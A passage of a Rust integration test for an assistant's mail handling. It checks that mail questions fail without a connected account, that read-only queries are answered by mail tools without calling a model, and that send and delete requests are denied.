    let (code, v) = w.http("POST", "/v1/kernel/turns", Some(body)).await;
    assert_eq!(code, 200, "{v}");
    v
}

#[tokio::test(flavor = "multi_thread")]
async fn a_turn_marked_as_mail_reads_the_account_with_no_model() {
    let (w, google) = gmail_world(|_| {}).await;
    let r = say_mail(&w, "c0", "What is the revenue in my documents?").await;
    assert!(
        r["turn"]["status"] == "failed" && text(&r).contains("No mail account is connected"),
        "{r}"
    );
    connect(&w, &google).await;
    for (i, (asked, tool, holds)) in [
        (
            "What emails need my attention?",
            "mail.attention",
            "Release plan",
        ),
        (
            "What deadlines are in my email?",
            "mail.attention",
            "29 Dec",
        ),
        (
            "What are they asking me for in the email about the release plan?",
            "mail.read",
            "currently asks",
        ),
        (
            "Show me the whole email thread about the release plan",
            "mail.read",
            "database migration by Friday",
        ),
    ]
    .into_iter()
    .enumerate()
    {
        let r = say_mail(&w, &format!("c{}", i + 1), asked).await;
        assert!(
            r["turn"]["status"] == "answered" && r["turn"]["action"]["tool"] == tool,
            "{asked}: {r}"
        );
        assert!(text(&r).contains(holds), "{asked}: {r}");
        assert_eq!(r["turn"]["grounding"], "email", "{r}");
        assert_eq!(r["model_calls"], 0, "{r}");
    }
    for asked in ["Send Ravi a reply saying yes", "Please delete that email"] {
        let r = say_mail(&w, "c9", asked).await;
        assert!(
            r["turn"]["status"] == "denied" && r["turn"]["action"].is_null(),
            "{r}"
        );
    }
    assert!(w.model_calls().is_empty(), "no model was asked anything");
    let (code, _) = w
        .http(
            "POST",
            "/v1/kernel/turns",
            Some(json!({"utterance": "hello", "source": "web"})),
        )
        .await;
    assert_eq!(code, 400);
}
